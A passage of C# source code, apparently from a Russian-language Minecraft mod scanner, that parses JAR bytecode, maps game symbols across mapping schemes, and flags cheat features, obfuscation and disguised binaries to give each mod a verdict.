                    case 0xB9: { int idx = r.ReadU2(); r.Skip(2); MemberRef mr = ResolveMemberRef(cp, idx); if (mr != null) mi.MethodCalls.Add(mr); } break;
                    case 0xBA: r.Skip(4); mi.InvokeDynamicOps++; break;
                    case 0xBB: { string cn = GetClassName(cp, r.ReadU2()); if (!string.IsNullOrEmpty(cn)) mi.NewClasses.Add(cn); } break;
                    case 0xC4: { byte sub = r.ReadU1(); r.Skip(sub == 0x84 ? 4 : 2); } break;
                    case 0xC5: r.Skip(3); break;
                    case 0xC8: case 0xC9: r.Skip(4); break;
                    case 0xAA:
                        {
                            int pad = (4 - ((pcOff + 1) % 4)) % 4; r.Skip(pad); r.ReadS4();
                            int low = r.ReadS4(), high = r.ReadS4();
                            if (high >= low && (long)(high - low + 1) < 100000) r.Skip((high - low + 1) * 4); else r.Pos = codeEnd;
                        }
                        break;
                    case 0xAB:
                        {
                            int pad = (4 - ((pcOff + 1) % 4)) % 4; r.Skip(pad); r.ReadS4();
                            int npairs = r.ReadS4();
                            if (npairs >= 0 && npairs < 100000) r.Skip(npairs * 8); else r.Pos = codeEnd;
                        }
                        break;
                    default: break;
                }
            }
        }

        private static string HandleLdc(CpEntry[] cp, int idx, MethodInfo mi)
        {
            if (idx <= 0 || idx >= cp.Length || cp[idx] == null) return null;
            CpEntry e = cp[idx];
            if (e.Tag == 3) { mi.IntConstants.Add(e.IntVal); return e.IntVal.ToString(CultureInfo.InvariantCulture); }
            if (e.Tag == 4) { mi.NumericConstants.Add(e.FloatVal); return e.FloatVal.ToString(CultureInfo.InvariantCulture); }
            if (e.Tag == 6) { mi.NumericConstants.Add(e.DoubleVal); return e.DoubleVal.ToString(CultureInfo.InvariantCulture); }
            if (e.Tag == 8) { string s = GetUtf8(cp, e.Index1); if (s != null) mi.StringLiterals.Add(s); }
            return null;
        }
    }

    // ========================================================================
    // Minecraft Symbols (Fabric Intermediary + Yarn + Mojmap + Forge SRG)
    // ========================================================================
    internal static class McSymbols
    {
        public static bool IsLibraryClass(string c)
        {
            if (string.IsNullOrEmpty(c)) return false;
            return c.StartsWith("org/objectweb/asm/") || c.StartsWith("org/spongepowered/asm/") ||
                   c.StartsWith("com/llamalad7/mixinextras/") || c.StartsWith("com/google/") ||
                   c.StartsWith("io/netty/") || c.StartsWith("org/apache/") || c.StartsWith("org/slf4j/") ||
                   c.StartsWith("kotlin/") || c.StartsWith("kotlinx/") || c.StartsWith("org/jetbrains/") ||
                   c.StartsWith("org/joml/") || c.StartsWith("it/unimi/dsi/") || c.StartsWith("com/mojang/brigadier/") ||
                   c.StartsWith("com/mojang/serialization/") || c.StartsWith("com/mojang/datafixers/") ||
                   c.StartsWith("com/fasterxml/jackson/") || c.StartsWith("org/yaml/snakeyaml/") ||
                   c.StartsWith("blue/endless/jankson/") || c.StartsWith("me/shedaniel/cloth/") ||
                   c.StartsWith("net/fabricmc/fabric/") || c.StartsWith("net/fabricmc/api/");
        }
        public static bool IsMinecraftClient(string c) { return c == "net/minecraft/class_310" || c == "net/minecraft/client/MinecraftClient" || c == "net/minecraft/client/Minecraft"; }
        public static bool IsInteractionManager(string c) { return c == "net/minecraft/class_636" || c == "net/minecraft/client/network/ClientPlayerInteractionManager" || c == "net/minecraft/client/multiplayer/MultiPlayerGameMode"; }
        public static bool IsEntity(string c) { return c == "net/minecraft/class_1297" || c == "net/minecraft/entity/Entity" || c == "net/minecraft/world/entity/Entity"; }
        public static bool IsLivingEntity(string c) { return c == "net/minecraft/class_1309" || c == "net/minecraft/entity/LivingEntity" || c == "net/minecraft/world/entity/LivingEntity"; }
        public static bool IsPlayerEntity(string c) { return c == "net/minecraft/class_1657" || c == "net/minecraft/entity/player/PlayerEntity" || c == "net/minecraft/world/entity/player/Player"; }
        public static bool IsClientPlayer(string c) { return c == "net/minecraft/class_746" || c == "net/minecraft/class_742" || c == "net/minecraft/client/network/ClientPlayerEntity" || c == "net/minecraft/client/network/AbstractClientPlayerEntity" || c == "net/minecraft/client/player/LocalPlayer" || c == "net/minecraft/client/player/AbstractClientPlayer"; }
        public static bool IsAnyEntityLike(string c) { return IsEntity(c) || IsLivingEntity(c) || IsPlayerEntity(c) || IsClientPlayer(c); }
        public static bool IsPlayerAbilities(string c) { return c == "net/minecraft/class_1656" || c == "net/minecraft/entity/player/PlayerAbilities" || c == "net/minecraft/world/entity/player/Abilities"; }
        public static bool IsMovePacket(string c) { return c.StartsWith("net/minecraft/class_2828") || c.StartsWith("net/minecraft/network/packet/c2s/play/PlayerMoveC2SPacket") || c.StartsWith("net/minecraft/network/protocol/game/ServerboundMovePlayerPacket"); }
        public static bool IsInteractEntityPacket(string c) { return c.StartsWith("net/minecraft/class_2824") || c.StartsWith("net/minecraft/network/packet/c2s/play/PlayerInteractEntityC2SPacket") || c.StartsWith("net/minecraft/network/protocol/game/ServerboundInteractPacket"); }
        public static bool IsClickSlotPacket(string c) { return c == "net/minecraft/class_2813" || c == "net/minecraft/network/packet/c2s/play/ClickSlotC2SPacket" || c == "net/minecraft/network/protocol/game/ServerboundContainerClickPacket"; }
        public static bool IsInteractBlockPacket(string c) { return c == "net/minecraft/class_2885" || c == "net/minecraft/network/packet/c2s/play/PlayerInteractBlockC2SPacket" || c == "net/minecraft/network/protocol/game/ServerboundUseItemOnPacket"; }
        public static bool IsVelocityPacket(string c) { return c == "net/minecraft/class_2743" || c == "net/minecraft/network/packet/s2c/play/EntityVelocityUpdateS2CPacket" || c == "net/minecraft/network/protocol/game/ClientboundSetEntityMotionPacket" || c == "net/minecraft/class_2664" || c == "net/minecraft/network/packet/s2c/play/ExplosionS2CPacket" || c == "net/minecraft/network/protocol/game/ClientboundExplodePacket"; }
        public static bool IsEndCrystalEntity(string c) { return c == "net/minecraft/class_1511" || c == "net/minecraft/entity/decoration/EndCrystalEntity" || c == "net/minecraft/world/entity/boss/enderdragon/EndCrystal"; }
        public static bool IsRenderTickCounter(string c) { return c == "net/minecraft/class_317" || c.StartsWith("net/minecraft/class_9779") || c.StartsWith("net/minecraft/client/render/RenderTickCounter") || c.StartsWith("net/minecraft/client/DeltaTracker") || c == "net/minecraft/client/Timer"; }
        public static bool IsAbstractBlockOrState(string c) { return c == "net/minecraft/class_4970" || c == "net/minecraft/class_4970$class_4971" || c == "net/minecraft/class_2248" || c == "net/minecraft/class_2680" || c == "net/minecraft/class_2404" || c == "net/minecraft/class_2560" || c.StartsWith("net/minecraft/block/AbstractBlock") || c == "net/minecraft/block/Block" || c == "net/minecraft/block/BlockState" || c == "net/minecraft/block/FluidBlock" || c == "net/minecraft/block/CobwebBlock" || c.StartsWith("net/minecraft/world/level/block/state/BlockBehaviour") || c == "net/minecraft/world/level/block/Block" || c == "net/minecraft/world/level/block/LiquidBlock" || c == "net/minecraft/world/level/block/WebBlock"; }
        public static bool IsClientConnectionOrNetHandler(string c) { return c == "net/minecraft/class_2535" || c == "net/minecraft/class_634" || c == "net/minecraft/class_8673" || c == "net/minecraft/network/ClientConnection" || c == "net/minecraft/client/network/ClientPlayNetworkHandler" || c == "net/minecraft/client/network/ClientCommonNetworkHandler" || c == "net/minecraft/network/Connection" || c == "net/minecraft/client/multiplayer/ClientPacketListener" || c == "net/minecraft/client/multiplayer/ClientCommonPacketListenerImpl"; }
        public static bool IsGameRenderer(string c) { return c == "net/minecraft/class_757" || c == "net/minecraft/client/render/GameRenderer" || c == "net/minecraft/client/renderer/GameRenderer"; }
        public static bool IsCamera(string c) { return c == "net/minecraft/class_4184" || c == "net/minecraft/client/render/Camera" || c == "net/minecraft/client/Camera"; }
        public static bool IsKeyBindingOrInput(string c) { return c == "net/minecraft/class_304" || c == "net/minecraft/class_743" || c == "net/minecraft/class_744" || c == "net/minecraft/class_309" || c == "net/minecraft/class_312" || c == "net/minecraft/client/option/KeyBinding" || c == "net/minecraft/client/input/KeyboardInput" || c == "net/minecraft/client/input/Input" || c == "net/minecraft/client/Keyboard" || c == "net/minecraft/client/Mouse" || c == "net/minecraft/client/KeyMapping" || c == "net/minecraft/client/player/KeyboardInput" || c == "net/minecraft/client/player/Input" || c == "net/minecraft/client/KeyboardHandler" || c == "net/minecraft/client/MouseHandler"; }
        public static bool IsCoreGameplayClass(string c) { return IsMinecraftClient(c) || IsInteractionManager(c) || IsAnyEntityLike(c) || IsClientConnectionOrNetHandler(c) || IsGameRenderer(c) || IsRenderTickCounter(c) || IsAbstractBlockOrState(c) || IsCamera(c) || IsKeyBindingOrInput(c) || c == "net/minecraft/class_761" || c == "net/minecraft/client/render/WorldRenderer" || c == "net/minecraft/client/renderer/LevelRenderer" || c == "net/minecraft/class_898" || c == "net/minecraft/client/render/entity/EntityRenderDispatcher"; }

        public static string FriendlyClassName(string c)
        {
            if (IsMinecraftClient(c)) return "MinecraftClient (" + c + ")";
            if (IsInteractionManager(c)) return "InteractionManager (" + c + ")";
            if (IsClientPlayer(c)) return "ClientPlayerEntity (" + c + ")";
            if (IsPlayerEntity(c)) return "PlayerEntity (" + c + ")";
            if (IsLivingEntity(c)) return "LivingEntity (" + c + ")";
            if (IsEntity(c)) return "Entity (" + c + ")";
            if (IsRenderTickCounter(c)) return "RenderTickCounter (" + c + ")";
            if (IsGameRenderer(c)) return "GameRenderer (" + c + ")";
            if (IsCamera(c)) return "Camera (" + c + ")";
            if (c == "net/minecraft/class_2535") return "ClientConnection (class_2535)";
            if (c == "net/minecraft/class_634") return "ClientPlayNetworkHandler (class_634)";
            if (c == "net/minecraft/class_4970") return "AbstractBlock (class_4970)";
            if (c == "net/minecraft/class_2248") return "Block (class_2248)";
            return c;
        }

        public static bool IsItemUseCooldownField(MemberRef f) { return f != null && IsMinecraftClient(f.Owner) && ((f.Name == "field_1752" && f.Descriptor == "I") || f.Name == "itemUseCooldown" || f.Name == "rightClickDelay" || f.Name == "f_91067_"); }
        public static bool IsAttackCooldownField(MemberRef f) { return f != null && IsMinecraftClient(f.Owner) && ((f.Name == "field_1771" && f.Descriptor == "I") || f.Name == "attackCooldown" || f.Name == "missTime" || f.Name == "f_91078_"); }
        public static bool IsBlockBreakCooldownField(MemberRef f) { return f != null && IsInteractionManager(f.Owner) && ((f.Name == "field_3716" && f.Descriptor == "I") || f.Name == "blockBreakingCooldown" || f.Name == "destroyDelay" || f.Name == "f_105196_"); }
        public static bool IsJumpingCooldownField(MemberRef f) { return f != null && (IsLivingEntity(f.Owner) || IsPlayerEntity(f.Owner) || IsClientPlayer(f.Owner)) && ((f.Name == "field_6228" && f.Descriptor == "I") || f.Name == "jumpingCooldown" || f.Name == "noJumpDelay" || f.Name == "f_20954_"); }
        public static bool IsFlyingAbilityField(MemberRef f) { return f != null && IsPlayerAbilities(f.Owner) && ((f.Name == "field_7479" && f.Descriptor == "Z") || (f.Name == "field_7478" && f.Descriptor == "Z") || f.Name == "flying" || f.Name == "allowFlying" || f.Name == "mayfly" || f.Name == "f_35935_" || f.Name == "f_35936_"); }
        public static bool IsNoClipField(MemberRef f) { return f != null && IsAnyEntityLike(f.Owner) && ((f.Name == "field_5960" && f.Descriptor == "Z") || f.Name == "noClip" || f.Name == "noPhysics" || f.Name == "f_19794_"); }
        public static bool IsOnGroundPacketField(MemberRef f) { return f != null && IsMovePacket(f.Owner) && ((f.Name == "field_12891" && f.Descriptor == "Z") || f.Name == "onGround" || f.Name == "f_134123_"); }
        public static bool IsYawPitchField(MemberRef f) { return f != null && IsAnyEntityLike(f.Owner) && ((f.Name == "field_6031" && f.Descriptor == "F") || (f.Name == "field_5965" && f.Descriptor == "F") || f.Name == "yaw" || f.Name == "pitch" || f.Name == "yRot" || f.Name == "xRot" || f.Name == "f_19857_" || f.Name == "f_19858_"); }
        public static bool IsSetYawPitchMethod(MemberRef m) { return m != null && IsAnyEntityLike(m.Owner) && (m.Name == "method_36456" || m.Name == "method_36457" || m.Name == "setYaw" || m.Name == "setPitch" || m.Name == "setYRot" || m.Name == "setXRot" || m.Name == "method_5872" || m.Name == "changeLookDirection" || m.Name == "turn" || m.Name == "m_146922_" || m.Name == "m_146926_"); }
        public static bool IsAttackEntityMethod(MemberRef m) { if (m == null) return false; if (IsInteractionManager(m.Owner)) return m.Name == "method_2918" || m.Name == "attackEntity" || m.Name == "attack" || m.Name == "m_105223_"; if (IsInteractEntityPacket(m.Owner)) return m.Name == "method_34206" || m.Name == "attack" || m.Name == "createAttackPacket" || m.Name == "<init>"; return false; }
        public static bool IsDoAttackMethod(MemberRef m) { return m != null && IsMinecraftClient(m.Owner) && (m.Name == "method_1536" || m.Name == "doAttack" || m.Name == "startAttack" || m.Name == "m_91277_"); }
        public static bool IsDoItemUseMethod(MemberRef m) { return m != null && IsMinecraftClient(m.Owner) && (m.Name == "method_1583" || m.Name == "doItemUse" || m.Name == "startUseItem" || m.Name == "m_91278_"); }
        public static bool IsClickSlotMethod(MemberRef m) { return m != null && IsInteractionManager(m.Owner) && (m.Name == "method_2906" || m.Name == "clickSlot" || m.Name == "handleInventoryMouseClick" || m.Name == "m_171799_"); }
        public static bool IsInteractBlockMethod(MemberRef m) { return m != null && IsInteractionManager(m.Owner) && (m.Name == "method_2896" || m.Name == "interactBlock" || m.Name == "useItemOn" || m.Name == "m_233732_"); }
        public static bool IsSendPacketMethod(MemberRef m) { return m != null && IsClientConnectionOrNetHandler(m.Owner) && (m.Name == "method_52787" || m.Name == "method_2883" || m.Name == "method_10743" || m.Name == "method_52906" || m.Name == "sendPacket" || m.Name == "send" || m.Name == "m_104955_" || m.Name == "m_129512_"); }
        public static bool IsTotemItemField(MemberRef f) { return f != null && (f.Owner == "net/minecraft/class_1802" || f.Owner == "net/minecraft/item/Items" || f.Owner == "net/minecraft/world/item/Items") && (f.Name == "field_8288" || f.Name == "TOTEM_OF_UNDYING" || f.Name == "f_42748_"); }
        public static bool IsEndCrystalItemField(MemberRef f) { return f != null && (f.Owner == "net/minecraft/class_1802" || f.Owner == "net/minecraft/item/Items" || f.Owner == "net/minecraft/world/item/Items") && (f.Name == "field_8301" || f.Name == "END_CRYSTAL" || f.Name == "f_42746_"); }
        public static bool IsElytraItemField(MemberRef f) { return f != null && (f.Owner == "net/minecraft/class_1802" || f.Owner == "net/minecraft/item/Items" || f.Owner == "net/minecraft/world/item/Items") && (f.Name == "field_8833" || f.Name == "ELYTRA" || f.Name == "f_42741_"); }
        public static bool IsStartFallFlyingField(MemberRef f) { return f != null && ((f.Owner == "net/minecraft/class_2848$class_2849" && f.Name == "field_12982") || f.Name == "START_FALL_FLYING"); }
        public static bool IsSwapOffhandAction(MemberRef f) { return f != null && ((f.Owner == "net/minecraft/class_2846$class_2847" && f.Name == "field_12969") || f.Name == "SWAP_ITEM_WITH_OFFHAND"); }
        public static bool IsDisableDepthTestCall(MemberRef m, MethodInfo mi) { if (m == null) return false; if (m.Name == "disableDepthTest" || m.Name == "_disableDepthTest") return true; if (m.Name == "glDisable" && (m.Owner.Contains("GL11") || m.Owner.Contains("GlStateManager")) && mi != null && mi.IntConstants.Contains(2929)) return true; return false; }
        public static bool IsDepthFuncNoTestField(MemberRef f) { return f != null && (f.Name == "NO_DEPTH_TEST" || f.Name == "ALWAYS_DEPTH_TEST" || f.Name == "field_21346"); }
        public static bool IsCrosshairTargetField(MemberRef f) { return f != null && IsMinecraftClient(f.Owner) && (f.Name == "field_1765" || f.Name == "crosshairTarget" || f.Name == "hitResult" || f.Name == "f_91077_"); }
        public static bool IsEntityHitResult(string c) { return c == "net/minecraft/class_3966" || c == "net/minecraft/util/hit/EntityHitResult" || c == "net/minecraft/world/phys/EntityHitResult"; }
        public static bool IsAttackCooldownProgressMethod(MemberRef m) { return m != null && (IsPlayerEntity(m.Owner) || IsClientPlayer(m.Owner)) && (m.Name == "method_7261" || m.Name == "getAttackCooldownProgress" || m.Name == "getAttackStrengthScale" || m.Name == "m_36403_"); }
        public static bool IsWorldEntitiesMethod(MemberRef m) { return m != null && (m.Name == "method_18112" || m.Name == "method_18456" || m.Name == "getEntities" || m.Name == "getPlayers" || m.Name == "entitiesForRendering" || m.Name == "players"); }
        public static bool IsTrigCall(MemberRef m) { return m != null && (m.Owner == "java/lang/Math" || m.Owner == "java/lang/StrictMath" || m.Owner == "net/minecraft/class_3532" || m.Owner == "net/minecraft/util/math/MathHelper" || m.Owner == "net/minecraft/util/Mth") && (m.Name == "atan2" || m.Name == "hypot" || m.Name == "toDegrees" || m.Name == "method_15349"); }
        public static bool IsLerpOrWrapCall(MemberRef m) { return m != null && (m.Owner == "net/minecraft/class_3532" || m.Owner == "net/minecraft/util/math/MathHelper" || m.Owner == "net/minecraft/util/Mth") && (m.Name == "method_15393" || m.Name == "wrapDegrees" || m.Name == "method_16439" || m.Name == "lerp" || m.Name == "method_17821" || m.Name == "lerpAngleDegrees" || m.Name == "rotLerp" || m.Name == "approachDegrees"); }
        public static bool IsEntityPosCall(MemberRef m) { return m != null && IsAnyEntityLike(m.Owner) && (m.Name == "method_23317" || m.Name == "method_23318" || m.Name == "method_23321" || m.Name == "method_19538" || m.Name == "method_33571" || m.Name == "method_5829" || m.Name == "getX" || m.Name == "getY" || m.Name == "getZ" || m.Name == "getPos" || m.Name == "getEyePos" || m.Name == "getEyePosition" || m.Name == "position" || m.Name == "getBoundingBox" || m.Name == "m_20185_" || m.Name == "m_20186_" || m.Name == "m_20189_"); }
    }

    // ========================================================================
    // Static JAR Analyzer (Bytecode + Mixin + Refmap + Zone.Identifier + Signatures)
    // ========================================================================
    public class JarStaticAnalyzer
    {
        private static readonly JavaScriptSerializer Json = new JavaScriptSerializer { MaxJsonLength = int.MaxValue };

        public static List<ModReport> AnalyzePaths(List<string> paths)
        {
            List<string> jarFiles = new List<string>();
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            foreach (string rawPath in paths)
            {
                if (string.IsNullOrWhiteSpace(rawPath)) continue;
                string p = rawPath.Trim().Trim('"');
                if (File.Exists(p))
                {
                    if (seen.Add(Path.GetFullPath(p))) jarFiles.Add(Path.GetFullPath(p));
                }
                else if (Directory.Exists(p))
                {
                    try
                    {
                        foreach (string f in Directory.GetFiles(p, "*.jar", SearchOption.AllDirectories))
                            if (seen.Add(Path.GetFullPath(f))) jarFiles.Add(Path.GetFullPath(f));
                        foreach (string f in Directory.GetFiles(p, "*.litemod", SearchOption.AllDirectories))
                            if (seen.Add(Path.GetFullPath(f))) jarFiles.Add(Path.GetFullPath(f));
                    }
                    catch { }
                }
            }

            jarFiles.Sort(StringComparer.OrdinalIgnoreCase);
            List<ModReport> results = new List<ModReport>();
            foreach (string jar in jarFiles) results.Add(AnalyzeJarFile(jar));

            results.Sort(delegate(ModReport a, ModReport b)
            {
                int ra = VerdictRank(a.Verdict), rb = VerdictRank(b.Verdict);
                if (ra != rb) return ra.CompareTo(rb);
                if (a.CheatCount != b.CheatCount) return b.CheatCount.CompareTo(a.CheatCount);
                return string.Compare(a.FileName, b.FileName, StringComparison.OrdinalIgnoreCase);
            });
            return results;
        }

        private static int VerdictRank(string v) { return v == "forbidden" ? 0 : (v == "suspicious" ? 1 : (v == "error" ? 2 : 3)); }
        private static int CatRank(string c) { return c == "cheat" ? 0 : (c == "obfuscation" ? 1 : 2); }
        private static int SevRank(string s) { return s == "high" ? 0 : (s == "medium" ? 1 : 2); }

        public static ModReport AnalyzeJarFile(string filePath)
        {
            Stopwatch sw = Stopwatch.StartNew();
            ModReport report = new ModReport();
            report.FilePath = filePath;
            report.FileName = Path.GetFileName(filePath);
            report.ModName = Path.GetFileNameWithoutExtension(filePath);
            report.ModId = "";
            report.ModVersion = "";
            report.Loader = "Неизвестно";

            try
            {
                FileInfo fi = new FileInfo(filePath);
                report.FileSize = fi.Length;
                report.LastModified = fi.LastWriteTime.ToString("yyyy-MM-dd HH:mm:ss");
                report.Sha256 = ComputeSha256(filePath);
                report.DownloadSource = ReadZoneIdentifierUrl(filePath);

                using (FileStream fs = new FileStream(filePath, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                {
                    AnalyzeZipStream(fs, report, 0, "");
                }
            }
            catch (Exception ex)
            {
                report.Verdict = "error";
                report.VerdictLabel = "Ошибка чтения";
                report.ErrorMessage = ex.Message;
                sw.Stop();
                report.ScanTimeMs = Math.Round(sw.Elapsed.TotalMilliseconds, 1);
                return report;
            }

            foreach (Finding f in report.Findings)
            {
                if (f.Category == "cheat") report.CheatCount++;
                else if (f.Category == "capability") report.CapabilityCount++;
                else if (f.Category == "obfuscation") report.ObfuscationCount++;
            }

            report.Findings.Sort(delegate(Finding a, Finding b)
            {
                int ca = CatRank(a.Category), cb = CatRank(b.Category);
                if (ca != cb) return ca.CompareTo(cb);
                int sa = SevRank(a.Severity), sb = SevRank(b.Severity);
                if (sa != sb) return sa.CompareTo(sb);
                return string.Compare(a.Title, b.Title, StringComparison.OrdinalIgnoreCase);
            });

            if (report.CheatCount > 0) { report.Verdict = "forbidden"; report.VerdictLabel = "Запрещено"; }
            else if (report.ObfuscationCount > 0 || report.PartiallyUnparsed || HasHighRiskCap(report)) { report.Verdict = "suspicious"; report.VerdictLabel = "Подозрительно"; }
            else { report.Verdict = "clean"; report.VerdictLabel = "Чисто"; }

            sw.Stop();
            report.ScanTimeMs = Math.Round(sw.Elapsed.TotalMilliseconds, 1);
            return report;
        }

        private static bool HasHighRiskCap(ModReport r)
        {
            foreach (Finding f in r.Findings)
                if (f.Category == "capability" && (f.Severity == "high" || f.Severity == "medium")) return true;
            return false;
        }

        public static string ReadZoneIdentifierUrl(string filePath)
        {
            try
            {
                string adsPath = filePath + ":Zone.Identifier";
                if (!File.Exists(adsPath)) return "";
                string txt = File.ReadAllText(adsPath, Encoding.UTF8);
                Match mHost = Regex.Match(txt, "HostUrl=(.+)", RegexOptions.IgnoreCase);
                Match mRef = Regex.Match(txt, "ReferrerUrl=(.+)", RegexOptions.IgnoreCase);
                string host = mHost.Success ? mHost.Groups[1].Value.Trim() : "";
                string rf = mRef.Success ? mRef.Groups[1].Value.Trim() : "";
                if (!string.IsNullOrEmpty(host)) return host + (string.IsNullOrEmpty(rf) ? "" : " (ref: " + rf + ")");
                return rf;
            }
            catch { return ""; }
        }

        private static string ComputeSha256(string path)
        {
            using (SHA256 sha = SHA256.Create())
            using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
            {
                byte[] hash = sha.ComputeHash(fs);
                StringBuilder sb = new StringBuilder(64);
                for (int i = 0; i < hash.Length; i++) sb.Append(hash[i].ToString("x2"));
                return sb.ToString();
            }
        }

        private static void AnalyzeZipStream(Stream stream, ModReport report, int depth, string prefix)
        {
            List<ParsedClass> classes = new List<ParsedClass>();
            Dictionary<string, Dictionary<string, string>> refmap = new Dictionary<string, Dictionary<string, string>>(StringComparer.Ordinal);
            List<string> declaredMixins = new List<string>();
            List<string> accessWideners = new List<string>();
            List<string> nativeEntries = new List<string>();
            List<string> disguisedBinaries = new List<string>();
            List<string> hiddenNestedJars = new List<string>();
            List<string> manifestAnomalies = new List<string>();
            int zeroDateEntries = 0, totalEntries = 0, shortNameClasses = 0, missingSourceFileClasses = 0, nonLibClasses = 0;

            using (ZipArchive zip = new ZipArchive(stream, ZipArchiveMode.Read, true))
            {
                foreach (ZipArchiveEntry entry in zip.Entries)
                {
                    string name = entry.FullName;
                    if (name.EndsWith("/")) continue;
                    totalEntries++;
                    try { if (entry.LastWriteTime.Year <= 1980) zeroDateEntries++; } catch { }
                    string lower = name.ToLowerInvariant();

                    if (depth == 0)
                    {
                        if (lower == "fabric.mod.json") { report.Loader = "Fabric"; ParseFabricModJson(ReadEntryText(entry), report, declaredMixins); continue; }
                        if (lower == "quilt.mod.json") { report.Loader = "Quilt"; ParseQuiltModJson(ReadEntryText(entry), report); continue; }
                        if (lower == "meta-inf/neoforge.mods.toml") { report.Loader = "NeoForge"; ParseModsToml(ReadEntryText(entry), report); continue; }
                        if (lower == "meta-inf/mods.toml") { if (report.Loader == "Неизвестно") report.Loader = "Forge"; ParseModsToml(ReadEntryText(entry), report); continue; }
                        if (lower == "mcmod.info") { if (report.Loader == "Неизвестно") report.Loader = "Forge (Legacy)"; ParseMcmodInfo(ReadEntryText(entry), report); continue; }
                        if (lower == "meta-inf/manifest.mf") { ParseManifest(ReadEntryText(entry), report, manifestAnomalies); continue; }
                    }

                    if (lower == "net/java/i.cl" || lower.Contains("net/java/i.cl"))
                    {
                        disguisedBinaries.Add(prefix + name + " (сигнатура DoomsDay Client: net/java/i.cl)");
                    }

                    // Parse Mixin configs & Refmaps even if renamed (e.g. a.json / liminar.json / r.json without 'mixin'/'refmap' in filename!)
                    if (lower.EndsWith(".json") && entry.Length > 12 && entry.Length < 512 * 1024 && !lower.StartsWith("assets/") && !lower.StartsWith("data/"))
                    {
                        string txt = ReadEntryText(entry);
                        if (lower.Contains("refmap") || (txt.Contains("\"mappings\"") && (txt.Contains("named:intermediary") || txt.Contains("Lnet/minecraft/") || txt.Contains("class_"))))
                            ParseRefmapJson(txt, refmap);
                        else if (lower.Contains("mixin") || (txt.Contains("\"package\"") && (txt.Contains("\"mixins\"") || txt.Contains("\"client\""))))
                            ParseMixinConfigJson(txt, declaredMixins);
                        continue;
                    }

                    if (lower.EndsWith(".accesswidener") || lower.EndsWith("accesstransformer.cfg")) { accessWideners.Add(ReadEntryText(entry)); continue; }

                    if (lower.EndsWith(".dll") || lower.EndsWith(".so") || lower.EndsWith(".dylib") || lower.EndsWith(".exe") || lower.EndsWith(".sys"))
                    {
                        nativeEntries.Add(prefix + name);
                        report.PartiallyUnparsed = true;
                        report.UnparsedReasons.Add("Нативный бинарник: " + prefix + name);
                        continue;
                    }

                    if ((lower.EndsWith(".jar") || lower.EndsWith(".zip")) && depth < 2)
                    {
                        report.NestedJarCount++;
                        if (!lower.StartsWith("meta-inf/jars/")) hiddenNestedJars.Add(prefix + name);
                        if (!IsKnownBenignBundledJar(Path.GetFileName(lower)))
                        {
                            try
                            {
                                byte[] nb = ReadEntryBytes(entry, 40 * 1024 * 1024);
                                if (nb != null && nb.Length > 22)
                                    using (MemoryStream ms = new MemoryStream(nb)) AnalyzeZipStream(ms, report, depth + 1, prefix + name + "!/");
                            }
                            catch (Exception ex) { report.PartiallyUnparsed = true; report.UnparsedReasons.Add("Вложенный архив " + prefix + name + ": " + ex.Message); }
                        }
                        continue;
                    }

                    if (lower.EndsWith(".class") || lower.EndsWith(".class/"))
                    {
                        report.TotalClasses++;
                        byte[] cb = ReadEntryBytes(entry, 15 * 1024 * 1024);
                        ParsedClass pc = JvmClassParser.Parse(cb, prefix + name);
                        if (pc.ParseFailed)
                        {
                            report.UnparsedClasses++;
                            report.PartiallyUnparsed = true;
                            if (report.UnparsedReasons.Count < 10) report.UnparsedReasons.Add(prefix + name + ": " + pc.ParseError);
                        }
                        else
                        {
                            report.ParsedClasses++;
                            classes.Add(pc);
                            if (!McSymbols.IsLibraryClass(pc.ThisClass))
                            {
                                nonLibClasses++;
                                if (IsObfuscatedClassName(pc.ThisClass)) { shortNameClasses++; report.ObfuscatedClassCount++; }
                                if (!pc.HasSourceFile || string.IsNullOrWhiteSpace(pc.SourceFile) || (pc.SourceFile.Length <= 6 && pc.SourceFile.EndsWith(".java"))) missingSourceFileClasses++;
                                if (pc.CustomBootstrapCount > 0)
                                {
                                    report.CustomInvokeDynamicCount += pc.CustomBootstrapCount;
                                    report.PartiallyUnparsed = true;
                                    if (report.UnparsedReasons.Count < 10) report.UnparsedReasons.Add("Кастомный invokedynamic-обфускатор в " + pc.ThisClass);
                                }
                            }
                        }
                        continue;
                    }

                    if (entry.Length >= 4 && entry.Length <= 20 * 1024 * 1024)
                    {
                        bool isCommonRes = lower.EndsWith(".png") || lower.EndsWith(".ogg") || lower.EndsWith(".json");
                        bool isSkipText = lower.EndsWith(".mcmeta") || lower.EndsWith(".txt") || lower.EndsWith(".lang") || lower.EndsWith(".fsh") || lower.EndsWith(".vsh") || lower.EndsWith(".glsl") || lower.EndsWith(".properties") || lower.EndsWith(".ttf") || lower.EndsWith(".otf");
                        if (!isSkipText)
                        {
                            byte[] hdr = ReadEntryHeader(entry, 4);
                            if (hdr != null && hdr.Length == 4)
                            {
                                if (hdr[0] == 0xCA && hdr[1] == 0xFE && hdr[2] == 0xBA && hdr[3] == 0xBE)
                                    disguisedBinaries.Add(prefix + name + " (скрытый JVM .class / CAFEBABE)");
                                else if (hdr[0] == 0x4D && hdr[1] == 0x5A)
                                    disguisedBinaries.Add(prefix + name + " (скрытый PE/DLL / MZ)");
                                else if (!isCommonRes && hdr[0] == 0x50 && hdr[1] == 0x4B && hdr[2] == 0x03 && hdr[3] == 0x04)
                                    disguisedBinaries.Add(prefix + name + " (скрытый ZIP/JAR архив)");
                            }
                        }
                    }
                }
            }

            RunDetectionEngine(report, classes, refmap, accessWideners, nativeEntries, disguisedBinaries,
                hiddenNestedJars, manifestAnomalies, nonLibClasses, shortNameClasses, missingSourceFileClasses,
                zeroDateEntries, totalEntries);
        }

        private static bool IsKnownBenignBundledJar(string lf)
        {
            return lf.StartsWith("fabric-") || lf.StartsWith("mixinextras-") || lf.StartsWith("cloth-config") ||
                   lf.StartsWith("gson-") || lf.StartsWith("joml-") || lf.StartsWith("kotlin-") || lf.StartsWith("kotlinx-") ||
                   lf.StartsWith("jankson-") || lf.StartsWith("placeholder-api-") || lf.StartsWith("architectury-") ||
                   lf.StartsWith("midnightlib-") || lf.StartsWith("owo-sentinel-");
        }

        private static bool IsObfuscatedClassName(string className)
        {
            if (string.IsNullOrEmpty(className)) return false;
            string[] parts = className.Split('/');
            string simple = parts[parts.Length - 1];
            int dollar = simple.IndexOf('$');
            string outer = dollar >= 0 ? simple.Substring(0, dollar) : simple;
            if (outer.Length <= 2 && Regex.IsMatch(outer, "^[a-zA-Z0-9_]+$"))
            {
